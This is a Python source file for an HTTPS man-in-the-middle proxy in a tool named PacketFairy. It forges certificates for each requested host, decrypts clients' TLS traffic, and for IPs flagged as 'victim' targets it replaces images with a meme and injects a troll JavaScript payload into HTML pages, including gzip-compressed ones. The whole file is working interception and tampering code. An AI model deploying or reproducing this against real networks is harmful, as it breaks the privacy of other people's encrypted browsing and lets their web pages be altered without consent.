# Copyright (c) Thanh Duy-Steve Author (@thanhduykx) - original contributions. https://github.com/thanhduykx
"""Mitmproxy-style fake-cert HTTPS MITM proxy for PacketFairy.

Supports both:
1. Explicit HTTP ``CONNECT host:port`` proxying (browser/system proxy -> :8443).
2. Transparent TLS interception via SNI + optional WinDivert NAT lookup.

Inside the decrypted TLS tunnel, HTTP/1.1 responses are inspected and
tampered with the exact same PacketFairy spells (``meme`` and ``js``)
when the client IP has ``spells.https`` enabled.
"""
from __future__ import annotations

import logging
import socket
import ssl
import threading
import zlib
from typing import Callable

from packetfairy.engine.cert_authority import CertAuthority
from packetfairy.engine.payloads import TROLL_JS, gunzip, gzip_bytes, load_meme

logger = logging.getLogger(__name__)

_MAX_HEADER_BYTES = 64 * 1024
_SOCKET_TIMEOUT = 15.0


def _insert_js_bytes(body: bytes) -> bytes | None:
    lowered = body.lower()
    for tag in (b"<head", b"<body", b"<html"):
        idx = lowered.find(tag)
        if idx == -1:
            continue
        close = body.find(b">", idx)
        if close == -1:
            continue
        return body[: close + 1] + TROLL_JS.encode("utf-8") + body[close + 1 :]
    return None


class _BufReader:
    """Buffered socket reader that never over-reads past what we consume."""

    def __init__(self, sock: socket.socket) -> None:
        self.sock = sock
        self.buf = bytearray()

    def read_until(self, marker: bytes, max_bytes: int = _MAX_HEADER_BYTES) -> bytes | None:
        while True:
            idx = self.buf.find(marker)
            if idx != -1:
                end = idx + len(marker)
                out = bytes(self.buf[:end])
                del self.buf[:end]
                return out
            if len(self.buf) >= max_bytes:
                raise ValueError("HTTP header exceeds limit")
            chunk = self.sock.recv(4096)
            if not chunk:
                if not self.buf:
                    return None
                out = bytes(self.buf)
                self.buf.clear()
                return out
            self.buf.extend(chunk)

    def read_exact(self, n: int) -> bytes:
        while len(self.buf) < n:
            chunk = self.sock.recv(min(16384, n - len(self.buf)))
            if not chunk:
                break
            self.buf.extend(chunk)
        out = bytes(self.buf[:n])
        del self.buf[:n]
        return out

    def read_line(self) -> bytes:
        line = self.read_until(b"\r\n")
        return line if line is not None else b""

    def read_to_eof(self) -> bytes:
        chunks = [bytes(self.buf)]
        self.buf.clear()
        while True:
            chunk = self.sock.recv(16384)
            if not chunk:
                break
            chunks.append(chunk)
        return b"".join(chunks)


def _parse_headers(head_bytes: bytes) -> tuple[str, list[tuple[str, str]], dict[str, str]]:
    text = head_bytes.decode("iso-8859-1")
    lines = text.split("\r\n")
    start_line = lines[0]
    raw_headers: list[tuple[str, str]] = []
    header_map: dict[str, str] = {}
    for line in lines[1:]:
        if not line:
            continue
        if ":" in line:
            k, _, v = line.partition(":")
            raw_headers.append((k.strip(), v.strip()))
            header_map[k.strip().lower()] = v.strip()
    return start_line, raw_headers, header_map


def _build_head(start_line: str, headers: list[tuple[str, str]]) -> bytes:
    lines = [start_line] + [f"{k}: {v}" for k, v in headers] + ["", ""]
    return "\r\n".join(lines).encode("iso-8859-1")


def _read_chunked_body(reader: _BufReader) -> bytes:
    parts: list[bytes] = []
    while True:
        size_line = reader.read_line().strip()
        if not size_line:
            break
        size_hex = size_line.split(b";", 1)[0]
        size = int(size_hex, 16)
        if size == 0:
            # Consume trailing headers until empty line
            while True:
                trailer = reader.read_line()
                if not trailer or trailer == b"\r\n":
                    break
            break
        parts.append(reader.read_exact(size))
        reader.read_exact(2)  # trailing \r\n
    return b"".join(parts)


def _read_http_message(
    reader: _BufReader,
    *,
    is_request: bool,
    method: str = "",
) -> tuple[str, list[tuple[str, str]], dict[str, str], bytes] | None:
    head = reader.read_until(b"\r\n\r\n")
    if head is None or not head.strip():
        return None
    start_line, raw_headers, hmap = _parse_headers(head)

    if not is_request and method.upper() == "HEAD":
        return start_line, raw_headers, hmap, b""

    te = hmap.get("transfer-encoding", "").lower()
    if "chunked" in te:
        body = _read_chunked_body(reader)
        return start_line, raw_headers, hmap, body

    clen = hmap.get("content-length")
    if clen is not None:
        n = max(0, int(clen))
        body = reader.read_exact(n) if n > 0 else b""
        return start_line, raw_headers, hmap, body

    if is_request:
        return start_line, raw_headers, hmap, b""

    # Response without Content-Length or chunked: check status code
    parts = start_line.split(" ", 2)
    status = int(parts[1]) if len(parts) >= 2 and parts[1].isdigit() else 200
    if status in (204, 304) or (100 <= status < 200):
        return start_line, raw_headers, hmap, b""

    body = reader.read_to_eof()
    return start_line, raw_headers, hmap, body


def _parse_host_port(authority: str, default_port: int = 443) -> tuple[str, int]:
    authority = authority.strip()
    if authority.startswith("["):
        end = authority.find("]")
        if end != -1:
            host = authority[1:end]
            rest = authority[end + 1 :]
            if rest.startswith(":") and rest[1:].isdigit():
                return host, int(rest[1:])
            return host, default_port
    if ":" in authority:
        h, _, p = authority.rpartition(":")
        if p.isdigit():
            return h, int(p)
    return authority, default_port


def _normalize_unchunked_headers(
    headers: list[tuple[str, str]],
    hmap: dict[str, str],
    body: bytes,
    *,
    is_request: bool,
    start_line: str,
    method: str = "",
) -> list[tuple[str, str]]:
    """Strip Transfer-Encoding: chunked and emit Content-Length after de-chunking."""
    te = hmap.get("transfer-encoding", "").lower()
    if "chunked" not in te:
        return headers

    rebuilt = [
        (k, v)
        for k, v in headers
        if k.lower() not in ("transfer-encoding", "content-length")
    ]
    can_have_body = True
    if not is_request:
        parts = start_line.split(" ", 2)
        status = int(parts[1]) if len(parts) >= 2 and parts[1].isdigit() else 200
        if method.upper() == "HEAD" or status in (204, 304) or (100 <= status < 200):
            can_have_body = False
    if can_have_body:
        rebuilt.append(("Content-Length", str(len(body))))
    return rebuilt


class HttpsMitmProxy:
    """Fake-cert TLS MITM proxy listening on a local TCP port."""

    def __init__(
        self,
        engine,
        ca: CertAuthority | None = None,
        host: str = "0.0.0.0",
        port: int = 8443,
        orig_dst_lookup: Callable[[str, int], tuple[str, int] | None] | None = None,
        upstream_ssl_context: ssl.SSLContext | None = None,
    ) -> None:
        self.engine = engine
        self.ca = ca or CertAuthority()
        self.host = host
        self.port = port
        self.orig_dst_lookup = orig_dst_lookup
        self.upstream_ssl_context = upstream_ssl_context

        self._sock: socket.socket | None = None
        self._stop = threading.Event()
        self._thread: threading.Thread | None = None
        self.stats = {"connections": 0, "https_rewrites": 0}

    @property
    def bound_port(self) -> int:
        if self._sock is not None:
            return self._sock.getsockname()[1]
        return self.port

    def start(self) -> None:
        if self._thread and self._thread.is_alive():
            return
        self._stop.clear()
        sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        sock.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        sock.bind((self.host, self.port))
        sock.listen(128)
        sock.settimeout(0.5)
        self._sock = sock
        self._thread = threading.Thread(target=self._accept_loop, name="https-mitm", daemon=True)
        self._thread.start()
        logger.info("HTTPS MITM proxy listening on %s:%d", self.host, self.bound_port)

    def stop(self) -> None:
        self._stop.set()
        sock = self._sock
        self._sock = None
        if sock is not None:
            try:
                sock.close()
            except OSError:
                pass
        if self._thread:
            self._thread.join(timeout=3)
            self._thread = None
        logger.info("HTTPS MITM proxy stopped")

    def _accept_loop(self) -> None:
        while not self._stop.is_set() and self._sock is not None:
            try:
                client, addr = self._sock.accept()
            except socket.timeout:
                continue
            except OSError:
                break
            self.stats["connections"] += 1
            t = threading.Thread(
                target=self._handle_client,
                args=(client, addr),
                daemon=True,
            )
            t.start()

    def _make_upstream_ctx(self) -> ssl.SSLContext:
        if self.upstream_ssl_context is not None:
            return self.upstream_ssl_context
        ctx = ssl.create_default_context()
        return ctx

    def _handle_client(self, client: socket.socket, addr: tuple[str, int]) -> None:
        peer_ip, peer_port = addr[0], addr[1]
        upstream_tls: ssl.SSLSocket | None = None
        client_tls: ssl.SSLSocket | None = None
        try:
            client.settimeout(_SOCKET_TIMEOUT)
            first = client.recv(16, socket.MSG_PEEK)
            if not first:
                return

            connect_target: tuple[str, int] | None = None
            if first.upper().startswith(b"CONNECT "):
                reader = _BufReader(client)
                head = reader.read_until(b"\r\n\r\n")
                if not head:
                    return
                start_line, _, _ = _parse_headers(head)
                parts = start_line.split()
                if len(parts) < 2:
                    return
                connect_target = _parse_host_port(parts[1], 443)
                client.sendall(b"HTTP/1.1 200 Connection Established\r\n\r\n")

            def _on_sni(ssl_sock: ssl.SSLSocket, server_name: str | None, _ctx: ssl.SSLContext) -> None:
                ssl_sock._pf_sni = server_name  # type: ignore[attr-defined]
                cert_host = server_name or (connect_target[0] if connect_target else None)
                if cert_host:
                    ssl_sock.context = self.ca.get_ssl_context(cert_host)

            base_ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_SERVER)
            base_ctx.minimum_version = ssl.TLSVersion.TLSv1_2
            default_pem = self.ca._mint_leaf_pem(connect_target[0] if connect_target else "localhost")
            base_ctx.load_cert_chain(certfile=str(default_pem))
            base_ctx.sni_callback = _on_sni
            client_tls = base_ctx.wrap_socket(client, server_side=True)

            sni = getattr(client_tls, "_pf_sni", None)
            if connect_target is not None:
                target_host, target_port = connect_target
            elif self.orig_dst_lookup is not None and (orig := self.orig_dst_lookup(peer_ip, peer_port)):
                target_host, target_port = orig
            elif sni:
                target_host, target_port = sni, 443
            else:
                return

            raw_up = socket.create_connection((target_host, target_port), timeout=_SOCKET_TIMEOUT)
            up_ctx = self._make_upstream_ctx()
            upstream_tls = up_ctx.wrap_socket(raw_up, server_hostname=sni or target_host)

            self._relay_http_loop(client_tls, upstream_tls, peer_ip, sni or target_host)
        except (OSError, ssl.SSLError, ValueError) as exc:
            logger.debug("HTTPS MITM session (%s:%d) ended: %s", peer_ip, peer_port, exc)
        finally:
            for s in (client_tls, upstream_tls, client):
                if s is not None:
                    try:
                        s.close()
                    except OSError:
                        pass

    def _relay_http_loop(
        self,
        client_tls: ssl.SSLSocket,
        upstream_tls: ssl.SSLSocket,
        peer_ip: str,
        host_label: str,
    ) -> None:
        c_reader = _BufReader(client_tls)
        u_reader = _BufReader(upstream_tls)

        while not self._stop.is_set():
            req = _read_http_message(c_reader, is_request=True)
            if req is None:
                break
            req_line, req_headers, req_hmap, req_body = req
            method = req_line.split(" ", 1)[0].upper()

            # Rewrite Accept-Encoding so we only receive plain or gzip (not br/zstd)
            out_req_headers = []
            for k, v in req_headers:
                kl = k.lower()
                if kl == "accept-encoding":
                    out_req_headers.append((k, "gzip, identity"))
                elif kl == "proxy-connection":
                    continue
                else:
                    out_req_headers.append((k, v))
            out_req_headers = _normalize_unchunked_headers(
                out_req_headers, req_hmap, req_body, is_request=True, start_line=req_line
            )
            upstream_tls.sendall(_build_head(req_line, out_req_headers) + req_body)

            resp = _read_http_message(u_reader, is_request=False, method=method)
            if resp is None:
                break
            resp_line, resp_headers, resp_hmap, resp_body = resp

            out_headers, out_body = self._apply_spells(
                peer_ip, host_label, resp_headers, resp_hmap, resp_body
            )
            if out_headers is resp_headers:
                out_headers = _normalize_unchunked_headers(
                    resp_headers,
                    resp_hmap,
                    out_body,
                    is_request=False,
                    start_line=resp_line,
                    method=method,
                )
            client_tls.sendall(_build_head(resp_line, out_headers) + out_body)

            if req_hmap.get("connection", "").lower() == "close" or resp_hmap.get("connection", "").lower() == "close":
                break

    def _apply_spells(
        self,
        peer_ip: str,
        host_label: str,
        headers: list[tuple[str, str]],
        hmap: dict[str, str],
        body: bytes,
    ) -> tuple[list[tuple[str, str]], bytes]:
        victim = self.engine.get_target(peer_ip)
        if victim is None or not victim.spells.https:
            return headers, body

        spells = victim.spells
        ctype = hmap.get("content-type", "").lower()
        encoding = hmap.get("content-encoding", "").lower()

        new_body: bytes | None = None
        new_ctype: str | None = None
        new_encoding: str | None = encoding
        label: str | None = None

        if spells.meme and ctype.startswith("image/"):
            new_body = load_meme()
            new_ctype = "image/jpeg"
            new_encoding = ""
            label = "https-meme"
        elif spells.js and ctype.startswith("text/html"):
            plain = body
            if "gzip" in encoding or "deflate" in encoding:
                try:
                    plain = gunzip(body)
                except (OSError, zlib.error):
                    return headers, body
            injected = _insert_js_bytes(plain)
            if injected is not None:
                if "gzip" in encoding:
                    new_body = gzip_bytes(injected)
                    new_encoding = "gzip"
                else:
                    new_body = injected
                    new_encoding = ""
                label = "https-js"

        if new_body is None:
            return headers, body

        rebuilt: list[tuple[str, str]] = []
        for k, v in headers:
            kl = k.lower()
            if kl in ("content-length", "transfer-encoding", "content-encoding"):
                continue
            if kl == "content-type" and new_ctype is not None:
                rebuilt.append(("Content-Type", new_ctype))
                continue
            rebuilt.append((k, v))

        if new_encoding:
            rebuilt.append(("Content-Encoding", new_encoding))
        rebuilt.append(("Content-Length", str(len(new_body))))

        self.stats["https_rewrites"] += 1
        self.engine.log(f"🔐⚡ Da ban phep {label} qua HTTPS vao {peer_ip} ({host_label})")
        return rebuilt, new_body
